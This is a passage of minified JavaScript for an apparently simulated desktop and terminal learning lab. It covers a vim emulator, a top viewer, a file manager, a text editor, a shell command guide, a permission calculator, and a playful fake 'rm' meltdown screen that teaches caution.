change";return}if(N&&(x==="d"||x==="f")){u+=12;return}if(N&&(x==="u"||x==="b")){u-=12;return}if(N&&x==="c"){g="",y="Type  :q!  and press <Enter> to abandon all changes and exit Vim";return}if(N)return;if(/[1-9]/.test(x)||x==="0"&&/\d$/.test(g)){g+=x;return}let F=/^(\d*)(.*)$/.exec(g),T=+(F[1]||1),D=F[2],Y=()=>{f="i",O?.set("vim-insert")};if(g="",D){if(D==="g"){x==="g"&&(u=F[1]?T-1:0,p=0);return}if(D==="r"){x.length===1&&(v(),h[u]=k().slice(0,p)+x+k().slice(p+1));return}if(D==="Z")return x==="Z"?(_&&M(),c()):x==="Q"?c():void 0;let J=(te,B)=>{v();let Z=k();b={t:[Z.slice(te,B)],line:!1},D!=="y"&&(h[u]=Z.slice(0,te)+Z.slice(B),p=te),D==="c"&&Y(),O?.set("vim-"+D)};if(x===D){v(),b={t:h.slice(u,u+T),line:!0},D==="d"&&(h.splice(u,T),h.length||(h=[""]),T>2&&(y=`${T} fewer lines`)),D==="c"&&(h.splice(u,T,""),p=0,Y()),D==="y"&&T>2&&(y=`${T} lines yanked`),O?.set("vim-"+D+D);return}if(x==="w"||x==="e"){let te=(x==="w"&&D!=="c"?/^(\w+|[^\w\s]+)?\s*/:/^\s*(\w+|[^\w\s]+)?/).exec(k().slice(p));J(p,p+(te[0].length||1));return}if(x==="$")return J(p,k().length);if(x==="0")return J(0,p);if(x==="G"&&D==="d"){v(),b={t:h.splice(u),line:!0},h.length||(h=[""]);return}return}switch(x){case"h":case"ArrowLeft":case"Backspace":p-=T;break;case"l":case"ArrowRight":case" ":p+=T;break;case"j":case"ArrowDown":case"Enter":u+=T;break;case"k":case"ArrowUp":u-=T;break;case"w":for(let J=0;J<T;J++)W(1);break;case"b":for(let J=0;J<T;J++)W(-1);break;case"e":{let J=/^.\s*(\w+|[^\w\s]+)/.exec(k().slice(p));J&&(p+=J[0].length-1);break}case"0":case"Home":p=0;break;case"^":p=/^\s*/.exec(k())[0].length;break;case"$":case"End":p=k().length;break;case"G":u=F[1]?T-1:h.length-1;break;case"g":case"d":case"y":case"c":case"r":case"Z":g=(F[1]||"")+x;break;case"i":Y(),C.length,v();break;case"a":v(),f="i",p=Math.min(k().length,p+1),Y();break;case"I":v(),p=/^\s*/.exec(k())[0].length,Y();break;case"A":v(),Y(),p=k().length;break;case"o":v(),h.splice(u+1,0,""),u++,p=0,Y();break;case"O":v(),h.splice(u,0,""),p=0,Y();break;case"x":case"Delete":v(),b={t:[k().slice(p,p+T)],line:!1},h[u]=k().slice(0,p)+k().slice(p+T),O?.set("vim-x");break;case"D":v(),b={t:[k().slice(p)],line:!1},h[u]=k().slice(0,p);break;case"C":v(),h[u]=k().slice(0,p),Y();break;case"J":u<h.length-1&&(v(),h[u]=k()+" "+h.splice(u+1,1)[0].trim());break;case"p":case"P":if(b.t.length){v();for(let J=0;J<T;J++)if(b.line)h.splice(x==="p"?u+1:u,0,...b.t),x==="p"&&u++,p=0;else{let te=x==="p"?p+1:p;h[u]=k().slice(0,te)+b.t[0]+k().slice(te),p=te+b.t[0].length-1}O?.set("vim-p")}break;case"u":{let J=C.pop();J?(H.push([h.slice(),p,u]),[h,p,u]=J,y="1 change; before #1",O?.set("vim-u")):y="Already at oldest change";break}case":":case"/":case"?":f=":",w=x;break;case"n":$(1);break;case"N":$(-1);break;case"V":case"v":f="v",j=u;break;case"Escape":A=null;break}},U=x=>{for(let N of x)if(N===`
`){let F=k();h[u]=F.slice(0,p),h.splice(u+1,0,F.slice(p)),u++,p=0}else h[u]=k().slice(0,p)+N+k().slice(p),p++;_=!0};return d.addEventListener("wheel",x=>{u+=Math.sign(x.deltaY)*3,q()},{passive:!0}),this.editing=()=>_,{resize:q,paste:x=>{f==="i"&&(U(x.replace(/\r/g,"")),q())},text:x=>{f==="i"&&(U(x),q())},key:x=>{let N=x.key;if(/^(Shift|Control|Alt|Meta|CapsLock|Dead|Process|Unidentified)$/.test(N)||x.metaKey||x.isComposing)return!1;let F=x.ctrlKey;if(f==="i")if(N==="Escape"||F&&(N==="["||N==="c"))f="n",p--,O?.set("vim-esc");else if(N==="Enter")U(`
`);else if(N==="Backspace"){if(p>0)h[u]=k().slice(0,p-1)+k().slice(p),p--;else if(u>0){let T=h.splice(u,1)[0];u--,p=k().length,h[u]+=T}_=!0}else if(N==="Delete")h[u]=k().slice(0,p)+k().slice(p+1);else if(N==="Tab")U("    ");else if(N==="ArrowLeft")p--;else if(N==="ArrowRight")p++;else if(N==="ArrowUp")u--;else if(N==="ArrowDown")u++;else if(N==="Home")p=0;else if(N==="End")p=k().length;else if(N.length===1&&!F)U(N);else return!1;else if(f===":")if(N==="Enter"){if(E()===void 0&&!d.isConnected)return}else if(N==="Escape")f="n",w="";else if(N==="Backspace")w=w.slice(0,-1),w||(f="n");else if(N.length===1&&!F)w+=N;else return!1;else if(f==="v")if(N==="Escape"||N==="V"||N==="v")f="n";else if(N==="j"||N==="ArrowDown")u++;else if(N==="k"||N==="ArrowUp")u--;else if(N==="G")u=h.length-1;else if("dyx".includes(N)){let T=Math.min(j,u),D=Math.max(j,u);v(),b={t:h.slice(T,D+1),line:!0},N!=="y"&&(h.splice(T,D-T+1),h.length||(h=[""])),y=`${D-T+1} lines ${N==="y"?"yanked":"deleted"}`,u=T,f="n"}else return!1;else z(N,F);d.isConnected&&q()}}}).finally(()=>{this.editing=null})}top(t){return this.full((o,n)=>{let s=i("pre.pg.top");o.append(s);let r="cpu",a=null,l="",d=()=>{if(!o.isConnected)return;this.sh.procs.tick();let p=Math.max(4,Math.floor(s.clientHeight/(this.lh||19))-8);K(s).append(To(yo(t,p,r).replace(/\n\n/,`
${a!=null?"PID to signal/kill [default pid = 1184] "+a+"▏":l}
`)))},c=()=>{clearInterval(h),n()},h=setInterval(d,1400);return this.ctx.state?.set("top"),{resize:d,key:p=>{let u=p.key;if(a!=null){if(u==="Enter"){let m=this.sh.procs.kill(+a,15,t.who);l=m==="ok"?"":m==="EPERM"?" Failed signal pid "+a+": Operation not permitted":" Invalid PID",m==="ok"&&this.sh.note("killed",+a,15),a=null}else u==="Backspace"?a=a.slice(0,-1):u==="Escape"?a=null:/\d/.test(u)&&(a+=u);d();return}if(u==="q"||p.ctrlKey&&u==="c")return c();if(u==="M")r="mem",this.ctx.state?.set("top-mem");else if(u==="P")r="cpu";else if(u==="k")a="";else if(u==="h")l=" q quit   M sort by memory   P sort by CPU   k kill";else return!1;d()}}})}train(){return this.full((t,o)=>{let n=["      ====        ________                ___________ ","  _D _|  |_______/        \\__I_I_____===__|_________| ","   |(_)---  |   H\\________/ |   |        =|___ ___|   ","   /     |  |   H  |  |     |   |         ||_| |_||   ","  |      |  |   H  |__--------------------| [___] |   ","  | ________|___H__/__|_____/[][]~\\_______|       |   ","  |/ |   |-----------I_____I [][] []  D   |=======|__ ","__/ =| o |=-~~\\  /~~\\  /~~\\  /~~\\ ____Y___________|__ "," |/-=|___|=    ||    ||    ||    |_____/~\\___/        ","  \\_/      \\O=====O=====O=====O/      \\_/            "],s=i("pre.pg.train");t.append(s);let r=this.cols,a=0,l=setInterval(()=>{r-=2,a++;let d=["   (@@) (  ) (@)  ( )  @@    ()    @","  (   )   (@@@@)   (    )    (@@@)"][(a>>3)%2];s.textContent=`

`+[d,...n].map(c=>(r>=0?" ".repeat(r)+c:c.slice(-r)).slice(0,this.cols)).join(`
`),r<-56&&(clearInterval(l),o())},ve()?12:45);return{key:()=>{}}})}matrix(){return this.full((t,o)=>{let n=i("canvas.mx");t.append(n);let s=n.getContext("2d"),r,a,l,d=()=>{r=n.width=t.clientWidth,a=n.height=t.clientHeight,l=Array.from({length:Math.ceil(r/14)},()=>Math.random()*-40)};d();let c=setInterval(()=>{s.fillStyle="rgba(8,13,11,.16)",s.fillRect(0,0,r,a),s.font="14px JetBrains Mono,monospace",l.forEach((h,p)=>{let u=String.fromCharCode(33+Math.random()*90);s.fillStyle=Math.random()<.05?"#eafff2":"#34e27a",s.fillText(u,p*14,h*16),l[p]=h*16>a&&Math.random()>.95?0:h+1})},55);return{resize:d,key:h=>{(h.key==="q"||h.key==="Escape"||h.ctrlKey)&&(clearInterval(c),o())}}})}meltdown(){return this.full((t,o)=>{t.classList.add("melt");let n=i("pre.pg");t.append(n);let s=["removed '/boot/vmlinuz-6.8.0-49-generic'","removed '/etc/passwd'","removed '/home/learner/every photo you ever took'","removed '/usr/bin/ls'","removed '/usr/bin/rm'","","Kernel panic - not syncing: someone typed the thing","","...","","Just kidding. This computer is simulated, so everything is still here.","On a real server, that was the whole server.","","Rule: read every rm command twice, and check where / and * are.","","Press any key to get your shell back."],r=0,a=setInterval(()=>{n.append(s[r++]+`
`),r>=s.length&&clearInterval(a)},170);return this.ctx.state?.note("egg","rmroot"),{key:()=>{r>=s.length&&o()}}})}close(){this.dead=!0,this.ro.disconnect(),document.removeEventListener("selectionchange",this.sel),this.sh.job?.interrupt()}},bn={title:"Terminal",w:860,h:520,min:[340,200],desc:"command line shell bash",create(e,t){let o=new So(e,t);return t.machine.term=o,{term:o,open:n=>n?.type&&o.type(n.type),mounted:()=>o.ta.focus(),canClose:()=>!(o.editing?.()&&!confirm("There are unsaved changes in the editor. Close the terminal anyway?")),close:()=>{o.close(),t.machine.term===o&&(t.machine.term=null)},title:`${t.machine.user}@${t.machine.host}`}}};Ne();at();var Ae="/C/$Recycle.Bin",zs=e=>e==="/C"?"C:\\":e.replace(/^\/C/,"C:").replace(/\//g,"\\"),Be=(e,t)=>e.skin==="ws"?zs(t):t,Us={exe:"Application",txt:"Text file",md:"Markdown file",log:"Log file",csv:"CSV file",pdf:"PDF document",jpg:"JPEG image",png:"PNG image",zip:"Zip archive",gz:"Gzip archive",sh:"Shell script",docx:"Document",xlsx:"Spreadsheet",conf:"Config file",url:"Internet shortcut",html:"Web page",dll:"System library",db:"Database",php:"PHP script",lnk:"Shortcut"},$o=(e,t)=>t.t==="d"?"Folder":t.t==="l"?"Link":Us[(/\.(\w+)$/.exec(e)?.[1]??"").toLowerCase()]??(t.mode&73?"Program":"File"),Ze=null,vn={title:"Files",w:820,h:500,min:[340,240],single:!1,desc:"folders explorer",create(e,t){let o=t.machine,n=o.vfs,s=o.skin==="ws",r=()=>({name:o.user,...o.users[o.user]}),a=t.args?.path??o.home,l=null,d=[],c=[],h="list",p=["name",1],u=!1,m=t.state,f=i("div.f-crumbs"),w=i("div.f-list",{tabIndex:0,"data-focus":"",role:"grid",ariaLabel:"Files"}),g=i("nav.f-side"),y=i("div.f-foot");w.dataset.focus="";let b=($,E,W)=>i("button.ib",{type:"button",ariaLabel:E,title:E,onClick:W},ae($)),C=b("back","Back",()=>{d.length&&(c.push(a),a=d.pop(),I())}),H=b("fwd","Forward",()=>{c.length&&(d.push(a),a=c.pop(),I())}),A=b("up","Up one folder",()=>_(xe(a)));e.append(i("div.f-top",{},C,H,A,f,b("grid","Switch view",()=>{h=h==="list"?"grid":"list",I()}),!s&&i("button.ib",{type:"button",title:"Show hidden files",ariaLabel:"Show hidden files",onClick:$=>{u=!u,$.currentTarget.classList.toggle("on",u),m?.set("files.hidden"),I()}},".*")),i("div.f-main",{},g,w),y);let P=($,E)=>{V("bad"),t.desk.notify(E,$ instanceof ne?$.message+".":String($),{icon:"files",kind:"bad"})},_=$=>{try{n.list($,r())}catch(E){return P(E,`Cannot open ${de($)}`)}$!==a&&(d.push(a),c=[],a=$,l=null,m?.note("listed",$),I(!0))},G=$=>{let E=ce($,a),W=n.tryGet(E);if(!W)return;if(W.t==="d")return _(E);if(a===Ae)return t.desk.notify("This file is in the recycle bin","Restore it first. Right-click the file and choose Restore.",{icon:"bin"});if(/\.url$/.test($)){let U=/https?:\/\/\S+/.exec(W.data)?.[0];m?.note("open-link",U);return}let z=Object.entries(o.assoc??{}).find(([U])=>E.toLowerCase().endsWith(U));if(z)return t.desk.open(z[1],{path:E});if(W.bin)return/\.(jpe?g|png)$/i.test($)?t.desk.notify($,"Pictures are not drawn in this lab. You can still look at the raw bytes.",{icon:"files",action:t.desk.apps.includes("hex")&&{label:"Open in Hex Viewer",run:()=>t.desk.open("hex",{path:E})}}):t.desk.notify(`Cannot open ${$}`,"No app here can show this file as text.",{icon:"files",action:t.desk.apps.includes("hex")&&{label:"Open in Hex Viewer",run:()=>t.desk.open("hex",{path:E})}});try{n.read(E,r()),t.desk.open("editor",{path:E})}catch(U){P(U,`Cannot open ${$}`)}},j={rename:$=>{let E=[...w.querySelectorAll("[data-n]")].find(x=>x.dataset.n===$),W=E?.querySelector(".f-n");if(!W)return;let z=i("input.f-ren",{value:$,ariaLabel:"New name",onKeydown:x=>{x.stopPropagation(),x.key==="Enter"&&z.blur(),x.key==="Escape"&&(z.value=$,z.blur())},onBlur:()=>{let x=z.value.trim();if(x&&x!==$&&!x.includes("/"))try{if(n.exists(ce(x,a)))throw new ne("EEXIST");n.move(ce($,a),ce(x,a),r()),l=x}catch(N){P(N,`Cannot rename ${$}`)}I()}});W.replaceWith(z),z.focus();let U=$.lastIndexOf(".");z.setSelectionRange(0,U>0?U:$.length)},del:$=>{let E=ce($,a);try{s&&a!==Ae?(n.move(E,Ae+"/"+$,r()),(o.binFrom??={})[$]=E,m?.note("file-binned",E)):(n.remove(E,r(),{recursive:!0}),m?.note("file-deleted",E)),l=null}catch(W){P(W,`Cannot delete ${$}`)}},restore:$=>{try{n.move(Ae+"/"+$,o.binFrom?.[$]??o.home+"/"+$,r())}catch(E){P(E,`Cannot restore ${$}`)}},paste:()=>{if(!Ze)return;let $=de(Ze.path),E=ce($,a);n.exists(E)&&(E=ce($.replace(/(\.[^.]+)?$/," (copy)$1"),a));try{Ze.cut?n.move(Ze.path,E,r()):n.copy(Ze.path,E,r()),Ze.cut&&(Ze=null)}catch(W){P(W,"Cannot paste")}},mk:$=>{let E=$?"New folder":"New file.txt",W=2;for(;n.exists(ce(E,a));)E=$?`New folder ${W++}`:`New file ${W++}.txt`;try{$?n.mkdir(ce(E,a),r()):n.write(ce(E,a),"",r()),I(),j.rename(E)}catch(z){P(z,"Cannot create it here")}}},O=$=>{let E=ce($,a),W=n.tryGet(E,{follow:!1});if(!W)return;m?.note("props",E),m?.set("props:"+E);let z=n.size(W),U=[["Type",$o($,W)],["Detected as",W.t==="f"?Yt(W).split(",")[0]:"-"],["Location",Be(o,a)],["Size",`${We(z)} (${z.toLocaleString("en")} bytes)`],["Modified",me("%e %b %Y, %H:%M",W.m)],...s?[["Owner",W.u],["Publisher",W.pub??(/\.exe$/i.test($)?"Unknown (not signed)":"-")]]:[["Owner",`${W.u} : ${W.g}`],["Permissions",`${Ce(W)}  (${St(W)})`],["Inode",W.ino]]],x=i("div.f-props",{role:"dialog",ariaLabel:"Properties"},i("div.f-ph",{},ht($,W,40),i("b",{},$),i("button.ib",{type:"button",ariaLabel:"Close",onClick:()=>x.remove()},ae("close",16))),i("dl",{},U.map(([N,F])=>[i("dt",{},N),i("dd",{},F)])));e.querySelector(".f-props")?.remove(),e.append(x),he(x,[{opacity:0,transform:"translateY(8px)"},{opacity:1,transform:"none"}],{duration:150}),x.querySelector("button").focus()},S=($,E)=>{if($.preventDefault(),$.stopPropagation(),E){R(E);let W=ce(E,a),z=n.tryGet(W,{follow:!1});t.desk.menu($,a===Ae?[{label:"Restore",run:()=>j.restore(E)},{label:"Delete for good",danger:!0,run:()=>j.del(E)},null,{label:"Properties",run:()=>O(E)}]:[{label:"Open",run:()=>G(E)},z.t==="f"&&t.desk.apps.includes("hex")?{label:"Open in Hex Viewer",run:()=>t.desk.open("hex",{path:W})}:null,null,{label:"Cut",run:()=>{Ze={path:W,cut:!0}}},{label:"Copy",run:()=>{Ze={path:W}}},{label:"Rename",run:()=>j.rename(E)},{label:"Delete",danger:!0,run:()=>j.del(E)},null,{label:"Properties",run:()=>O(E)}].filter((U,x,N)=>U||N[x-1]))}else t.desk.menu($,a===Ae?[{label:"Empty recycle bin",danger:!0,off:!n.list(Ae).length,run:()=>{for(let[W]of n.list(Ae))m?.note("file-deleted",o.binFrom?.[W]??W),n.remove(Ae+"/"+W,null,{recursive:!0});m?.set("bin-emptied"),V("close")}}]:[{label:"New folder",run:()=>j.mk(!0)},{label:"New text file",run:()=>j.mk(!1)},{label:"Paste",off:!Ze,run:j.paste},null,{label:"Refresh",run:()=>I()}])},R=$=>{l=$;for(let E of w.querySelectorAll("[data-n]")){let W=E.dataset.n===$;E.classList.toggle("sel",W),E.setAttribute("aria-selected",W)}v()},v=()=>{let $=0;try{$=n.list(a,r()).filter(([W])=>u||!W.startsWith(".")).length}catch{}let E=l&&n.tryGet(ce(l,a));K(y).append(i("span",{},`${$} item${$===1?"":"s"}`),E?i("span",{},`${l}${E.t==="f"?"  "+We(n.size(E))+(n.size(E)<1024?" B":""):""}`):"",a===Ae&&$?i("button.btn.sm",{type:"button",onClick:()=>{for(let[W]of n.list(Ae))m?.note("file-deleted",o.binFrom?.[W]??W),n.remove(Ae+"/"+W,null,{recursive:!0});m?.set("bin-emptied"),V("close")}},"Empty recycle bin"):"")},k=($,E,W)=>{if(Se())return;let z=null,U=null;$e(W,{threshold:7,start:()=>{z=i("div.f-ghost",{},ht($,n.get(ce($,a)),28),$),document.body.append(z),E.classList.add("ghosted")},move:(x,N,F)=>{z.style.transform=`translate(${F.clientX+10}px,${F.clientY+8}px)`,document.querySelector(".shield").style.pointerEvents="none";let T=document.elementFromPoint(F.clientX,F.clientY)?.closest("[data-drop]");document.querySelector(".shield").style.pointerEvents="",T!==U&&(U?.classList.remove("drop"),U=T&&T.dataset.drop!==ce($,a)&&T.dataset.drop!==a?T:null,U?.classList.add("drop"))},end:(x,N)=>{if(E.classList.remove("ghosted"),z?.remove(),U?.classList.remove("drop"),N&&U){let F=U.dataset.drop;try{if(F===Ae)return j.del($);let T=ce($,F);if(n.exists(T))throw new ne("EEXIST");n.move(ce($,a),T,r()),V("snap"),m?.note("dragged-file",T),m?.set("files.dragged")}catch(T){P(T,`Cannot move ${$}`)}}}})},I=$=>{n.exists(a)||(a=o.home),C.disabled=!d.length,H.disabled=!c.length,A.disabled=a==="/"||s&&a==="/C",K(f);let E=a.split("/").filter(Boolean),W=(F,T)=>i("button.crumb",{type:"button","data-drop":T,onClick:()=>_(T)},F);s||f.append(W("/","/"));let z="";E.forEach((F,T)=>{z+="/"+F,(T||!s)&&f.append(T?i("span.sep",{},ae("fwd",12)):""),f.append(W(s&&!T?"C:":a===Ae&&T?"Recycle Bin":F,z))}),f.scrollLeft=1e4,K(g).append(...(o.places??[]).filter(([,F])=>F===Ae||n.exists(F)).map(([F,T])=>i("button.f-pl",{type:"button",class:T===a?"on":"","data-drop":T,onClick:()=>_(T)},ht("x",{t:"d",mode:0},18),F)));let U=[],x=null;try{U=n.list(a,r())}catch(F){x=F}u||(U=U.filter(([F])=>!F.startsWith(".")));let N={name:([F,T])=>(T.t==="d"?"0":"1")+F.toLowerCase(),date:([,F])=>F.m,type:([F,T])=>$o(F,T),size:([,F])=>F.t==="d"?-1:n.size(F)}[p[0]];U.sort((F,T)=>(N(F)<N(T)?-1:N(F)>N(T)?1:0)*p[1]),K(w),w.className="f-list "+h,h==="list"&&w.append(i("div.f-head",{},[["name","Name"],["date","Modified"],["type","Type"],["size","Size"]].map(([F,T])=>i("button",{type:"button",onClick:()=>{p=[F,p[0]===F?-p[1]:1],I()}},T,p[0]===F?p[1]>0?" ▲":" ▼":"")))),x?w.append(i("p.f-empty",{},x.message)):U.length||w.append(i("p.f-empty",{},a===Ae?"The recycle bin is empty":"This folder is empty"));for(let[F,T]of U){let D=ce(F,a),Y=i("div.f-row",{role:"row",class:F===l?"sel":"","data-n":F,"data-drop":T.t==="d"?D:null,onPointerdown:J=>{J.target.closest("input")||(R(F),k(F,Y,J))},onDblclick:()=>G(F),onClick:J=>{J.pointerType==="touch"&&G(F)},onContextmenu:J=>S(J,F)},i("span.f-ic",{},ht(F,T,h==="grid"?44:22),T.t==="l"?i("i.lnk",{},"↗"):""),i("span.f-n",{},F));h==="list"&&Y.append(i("span.f-d",{},me("%d/%m/%Y %H:%M",T.m)),i("span.f-t",{},$o(F,T)),i("span.f-s",{},T.t==="d"?"":We(n.size(T))+(n.size(T)<1024?" B":""))),w.append(Y)}$&&he(w,[{opacity:.3,transform:"translateX(10px)"},{opacity:1,transform:"none"}],{duration:160}),v(),t.setTitle?.(a===Ae?"Recycle Bin":(E.at(-1)==="C"?"C:":E.at(-1))??"Files")};w.addEventListener("contextmenu",$=>{$.target.closest("[data-n]")||S($,null)}),w.addEventListener("pointerdown",$=>{$.target.closest("[data-n],.f-head")||R(null)}),w.addEventListener("keydown",$=>{if($.target!==w)return;let E=[...w.querySelectorAll("[data-n]")].map(U=>U.dataset.n),W=E.indexOf(l),z={ArrowDown:()=>R(E[Math.min(E.length-1,W+1)]),ArrowUp:()=>R(E[Math.max(0,W-1)]),Enter:()=>l&&G(l),Delete:()=>l&&j.del(l),F2:()=>l&&j.rename(l),Backspace:()=>!A.disabled&&_(xe(a))}[$.key];z&&E.length&&(z(),$.preventDefault(),w.querySelector(".sel")?.scrollIntoView({block:"nearest"}))});let q=0,M=n.on(()=>{cancelAnimationFrame(q),q=requestAnimationFrame(()=>{w.querySelector(".f-ren")||I()})});return I(),m?.note("listed",a),{close:M,open:$=>$.path&&_($.path)}}};Ne();var kn={title:"Text Editor",w:680,h:460,min:[320,220],single:!1,desc:"notes write",create(e,t){let o=t.machine,n={name:o.user,...o.users[o.user]},s=t.args?.path??null,r="",a=i("textarea.ed-t",{spellcheck:!1,ariaLabel:"Text",wrap:"off"}),l=i("div.ed-n"),d=i("div.ed-s");a.dataset.focus="";let c=f=>{s=f;try{r=o.vfs.read(f,n),t.state?.note("read",f)}catch{r=""}a.value=r,u()},h=()=>a.value!==r,p=()=>{if(!s)return t.desk.ask({title:"Save as",body:`The file goes in ${Be(o,o.home)}`,value:"untitled.txt",ok:"Save",icon:"editor",run:f=>{f&&(s=f.startsWith("/")?f:o.home+"/"+f,p())}}),!1;try{return o.vfs.write(s,a.value,n),r=a.value,t.state?.note("wrote",s),V("good"),u(),!0}catch(f){return V("bad"),t.desk.notify(`Could not save ${de(s)}`,f.message+".",{icon:"editor",kind:"bad"}),!1}},u=()=>{let f=a.value.split(`
`).length;l.childElementCount!==f&&K(l).append(...Array.from({length:f},(w,g)=>i("i",{},g+1))),t.setTitle?.(`${h()?"● ":""}${s?de(s):"Untitled"}`),m()},m=()=>{let f=a.value.slice(0,a.selectionStart).split(`
`);K(d).append(i("span",{},s?Be(o,s):"Not saved yet"),i("span",{},`Line ${f.length}, column ${f.at(-1).length+1}`))};return a.addEventListener("input",u),a.addEventListener("keyup",m),a.addEventListener("click",m),a.addEventListener("scroll",()=>{l.style.transform=`translateY(${-a.scrollTop}px)`}),a.addEventListener("keydown",f=>{(f.ctrlKey||f.metaKey)&&f.key.toLowerCase()==="s"&&(f.preventDefault(),p()),f.key==="Tab"&&(f.preventDefault(),a.setRangeText("  ",a.selectionStart,a.selectionEnd,"end"),u())}),e.append(i("div.ed-b",{},i("button.btn.sm",{type:"button",onClick:p},"Save"),i("span.dim",{},"Ctrl+S or ⌘S")),i("div.ed-m",{},i("div.ed-g",{},l),a),d),s?c(s):u(),{open:f=>c(f.path),canClose:()=>h()?(t.desk.ask({title:`Close ${s?de(s):"this file"} without saving?`,body:"Your changes will be lost.",ok:"Close without saving",danger:!0,icon:"editor",run:()=>{r=a.value,t.close()}}),!1):!0,title:s?de(s):"Untitled",mounted:()=>{a.focus(),a.setSelectionRange(0,0),u()}}}};Lt();var js=[["Tab","Complete a command or file name. Press twice to list the choices"],["↑ and ↓","Go through commands you typed before"],["Ctrl+C","Stop the running command, or clear the line"],["Ctrl+Z","Pause the running command. Use fg or bg to continue it"],["Ctrl+D","End input, or log out when the line is empty"],["Ctrl+L","Clear the screen"],["Ctrl+A / Ctrl+E","Jump to the start or end of the line"],["Ctrl+U / Ctrl+K","Cut everything before or after the cursor"],["Ctrl+W","Cut one word. In a browser on Windows or Linux this may close the tab"],["Ctrl+Y","Paste what you cut"],["Ctrl+R","Search your command history"],["!!","The last command. sudo !! is the famous one"],["!$","The last word of the last command"]],Bs=[["|","Send the output of one command into the next","ls /etc | wc -l"],[">","Write output to a file, replacing it","date > now.txt"],[">>","Add output to the end of a file","date >> log.txt"],["<","Read input from a file","sort < names.txt"],["2>","Send only error messages to a file","find / -name x 2> /dev/null"],["2>&1","Send errors to the same place as normal output","ls /nope > all.txt 2>&1"],["&&","Run the next command only if this one worked","mkdir a && cd a"],["||","Run the next command only if this one failed","grep -q x f || echo none"],[";","Run the next command either way","date; uptime"],["&","Run in the background","sleep 60 &"],["$( )","Use the output of a command inside another",'echo "I am $(whoami)"'],["*","Match any characters in a file name","ls *.txt"],["?","Match exactly one character","ls file?.log"],["[ ]","Match one character from a set","ls file[1-3].log"],["{ }","Make several words from one","mkdir -p app/{src,test}"],["~","Your home folder","cd ~"],[". and ..","This folder and the one above","cp ../a.txt ."],["' '","Keep every character exactly as typed","echo '$HOME'"],['" "',"Keep spaces, but still expand variables",'echo "$HOME"'],["\\","Take away the special meaning of the next character","cat my\\ file.txt"]];function Co(e){let t=i("input.g-q",{type:"search",placeholder:`Search ${Object.keys(ke).length} commands`,ariaLabel:"Search commands"}),o=i("div.g-side"),n=i("div.g-page"),s=null,r=d=>i("button.g-code",{type:"button",title:e?"Type this into the terminal":"Copy",onClick:()=>e?e(d):navigator.clipboard?.writeText(d)},i("code",{},d),i("span",{},e?"Try it":"Copy")),a=d=>{s=d;let c=ke[d];K(n),n.scrollTop=0,d==="#keys"?n.append(i("h2",{},"Keyboard shortcuts"),i("table.g-t",{},js.map(([h,p])=>i("tr",{},i("td",{},i("kbd",{},h)),i("td",{},p))))):d==="#syms"?n.append(i("h2",{},"Symbols the shell understands"),i("table.g-t",{},Bs.map(([h,p,u])=>i("tr",{},i("td",{},i("code",{},h)),i("td",{},p,r(u)))))):c&&ro(n,[i("div.g-h",{},i("h2",{},d),i("span.tag",{},c.cat),ue.data.cmds[d]?i("span.tag.ok",{},`Used ${ue.data.cmds[d]} time${ue.data.cmds[d]>1?"s":""}`):i("span.tag",{},"Not used yet")),i("p.g-sum",{},c.sum[0].toUpperCase()+c.sum.slice(1)+"."),i("pre.g-syn",{},c.syn),c.opts.length?[i("h3",{},"Options"),i("table.g-t",{},c.opts.map(([h,p])=>i("tr",{},i("td",{},i("code",{},h)),i("td",{},p[0].toUpperCase()+p.slice(1)))))]:"",i("h3",{},"Examples"),c.ex.map(([h,p])=>i("div.g-ex",{},r(h),i("p",{},p)))]),l()},l=()=>{let d=t.value.trim().toLowerCase();K(o),d||o.append(...[["#syms","Symbols: | > & *"],["#keys","Keyboard shortcuts"]].map(([h,p])=>i("button.g-i",{type:"button",class:s===h?"on":"",onClick:()=>a(h)},p)));let c=0;for(let h of qt){let p=Object.entries(ke).filter(([u,m])=>m.cat===h&&(!d||u.includes(d)||m.sum.toLowerCase().includes(d)));if(p.length){c+=p.length,o.append(i("div.g-c",{},h));for(let[u,m]of p)o.append(i("button.g-i",{type:"button",class:s===u?"on":"",title:m.sum,onClick:()=>a(u)},i("b",{},u),i("span",{},m.sum),ue.data.cmds[u]?i("i.done",{ariaLabel:"used"},ae("check",13)):""))}}!c&&d&&o.append(i("p.dim",{},"No command matches that. Try a simpler word."))};return t.addEventListener("input",l),t.addEventListener("keydown",d=>{d.key==="Enter"&&o.querySelector(".g-i")?.click()}),a("ls"),{el:i("div.guide",{},i("div.g-l",{},t,o),n),show:a,draw:l}}var xn={title:"Command Guide",w:840,h:520,min:[360,260],desc:"help manual reference commands",create(e,t){let o=Co(n=>{t.desk.open("terminal"),setTimeout(()=>t.machine.term?.type(n.replace(/^(\$|#) /,"")),60)});return e.append(o.el),t.args?.cmd&&o.show(t.args.cmd),{open:n=>n.cmd&&o.show(n.cmd)}}};Ne();var Tn={title:"Permission Calculator",w:620,h:470,min:[340,300],desc:"chmod mode octal",create(e,t){let o=420,n=!1,s=t.state,r=["Owner","Group","Everyone else"],a=[["r","Read",4],["w","Write",2],["x","Execute",1]],l=i("div.pc-g"),d=i("div.pc-o"),c=i("ul.pc-w"),h=i("input.pc-i",{value:"644",maxLength:4,inputMode:"numeric",ariaLabel:"Octal mode",onInput:()=>{/^[0-7]{3,4}$/.test(h.value)&&(o=parseInt(h.value,8),u(!0))}}),p=(f,w)=>{let g=["The owner","The group","Everyone else"][w],y=n?{4:"list the names inside",2:"add and delete files inside",1:"enter it"}:{4:"read it",2:"change it",1:"run it"},b=[4,2,1].filter(C=>f&C).map(C=>y[C]);return`${g} ${b.length?"can "+b.join(", ").replace(/, ([^,]*)$/," and $1"):"has no access"}.`},u=f=>{K(l).append(i("span"),...a.map(g=>i("b",{},g[1])),i("b",{},"Number")),r.forEach((g,y)=>{let b=(2-y)*3,C=o>>b&7;l.append(i("b.l",{},g),...a.map(([H,A,P])=>i("button.pc-b",{type:"button",class:C&P?"on":"",ariaPressed:String(!!(C&P)),ariaLabel:`${g}: ${A}`,onClick:()=>{o^=P<<b,V("tick"),u()}},C&P?H:"-",i("small",{},P))),i("span.pc-n",{},C))}),f||(h.value=o.toString(8).padStart(3,"0"));let w=Ce({t:n?"d":"f",mode:o});K(d).append(i("div",{},i("small",{},"As ls -l shows it"),i("code",{},w)),i("div",{},i("small",{},"In numbers"),h),i("div",{},i("small",{},"Command"),i("code",{},`chmod ${o.toString(8).padStart(3,"0")} ${n?"folder":"file"}`))),K(c).append(...[6,3,0].map((g,y)=>i("li",{},p(o>>g&7,y))),o&2?i("li.warn",{},n?"Anyone on this computer can change what is inside. That is rarely what you want.":"Anyone on this computer can change this file. That is rarely what you 